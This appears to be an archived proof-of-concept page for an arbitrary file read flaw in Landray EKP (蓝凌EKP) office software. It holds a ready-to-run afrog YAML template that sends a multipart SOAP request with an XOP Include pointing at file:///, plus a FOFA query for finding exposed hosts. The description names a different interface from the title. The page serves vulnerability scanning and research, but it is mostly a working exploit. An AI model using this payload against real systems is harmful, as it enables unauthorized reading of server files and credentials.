---
title: 'landray-oa-thirdImSyncForKKWebService-fileread: Landray OA thirdImSyncForKKWebService File Read'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-thirdImSyncForKKWebService-fileread.yaml
biupoc_url: https://poc.biu.life/ti/67B44Db3ceZ0sE8kH44IEfD1PDToRgbbVxPDjKOT4IyLbaN-RmXNs7IH261RzMX2eHz_pecyuauFPBVOZe8ASbpR1cVlGWlyWaR0w6OIwibi5tdde_4CXYc
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3thirdImSyncForKKWebService%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3524591.html
- https://www.cnblogs.com/Domren/articles/18748385
- https://github.com/projectdiscovery/nuclei-templates/issues/1399
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://blog.csdn.net/LiangYueSec/article/details/140541548
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# landray-oa-thirdImSyncForKKWebService-fileread: Landray OA thirdImSyncForKKWebService File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/67B44Db3ceZ0sE8kH44IEfD1PDToRgbbVxPDjKOT4IyLbaN-RmXNs7IH261RzMX2eHz_pecyuauFPBVOZe8ASbpR1cVlGWlyWaR0w6OIwibi5tdde_4CXYc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Landray EKP System sysFormMainDataInsystemWebservice interface has an arbitrary file read vulnerability.fofa: body="Com_Parameter"

## PoC

```yaml
id: landray-oa-thirdImSyncForKKWebService-fileread

info:
  name: Landray OA thirdImSyncForKKWebService File Read
  author: ZacharyZcR
  severity: high
  verified: true
  description: |-
    Landray EKP System sysFormMainDataInsystemWebservice interface has an arbitrary file read vulnerability.
    fofa: body="Com_Parameter"
  reference:
    - https://github.com/wy876/POC/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3sysFormMainDataInsystemWebservice%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  tags: landray,fileread
  created: 2024/12/30

set:
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /sys/webservice/thirdImSyncForKKWebService
      headers:
        Content-Type: multipart/related; boundary=----WebKitFormBoundary{{rboundary}}
        SOAPAction: ""
        Accept-Encoding: gzip, deflate
      body: |
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="message"; filename="asdadads.aspx"

        <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://webservice.kk.im.third.kmss.landray.com/">
        <soapenv:Header/>
        <soapenv:Body>
        <web:getTodo>
        <arg0>
            <otherCond>1</otherCond>
            <pageNo>1</pageNo> 
            <rowSize>1</rowSize> 
            <targets>1</targets>
            <type><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="file:///"/></type>
        </arg0>
        </web:getTodo>
        </soapenv:Body>
        </soapenv:Envelope>
        ------WebKitFormBoundary{{rboundary}}--
    expression: response.status == 500 && response.body.bcontains(b'Unmarshalling Error')
expression: r0()
```

独立文件：[`pocs/2025/2025_landray-oa-thirdimsyncforkkwebservice-fileread-landray-oa-thirdimsyncforkkwebservice-file.yaml`](../../pocs/2025/2025_landray-oa-thirdimsyncforkkwebservice-fileread-landray-oa-thirdimsyncforkkwebservice-file.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-thirdImSyncForKKWebService-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3thirdImSyncForKKWebService%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3524591.html
- https://www.cnblogs.com/Domren/articles/18748385
- https://github.com/projectdiscovery/nuclei-templates/issues/1399
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://blog.csdn.net/LiangYueSec/article/details/140541548
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
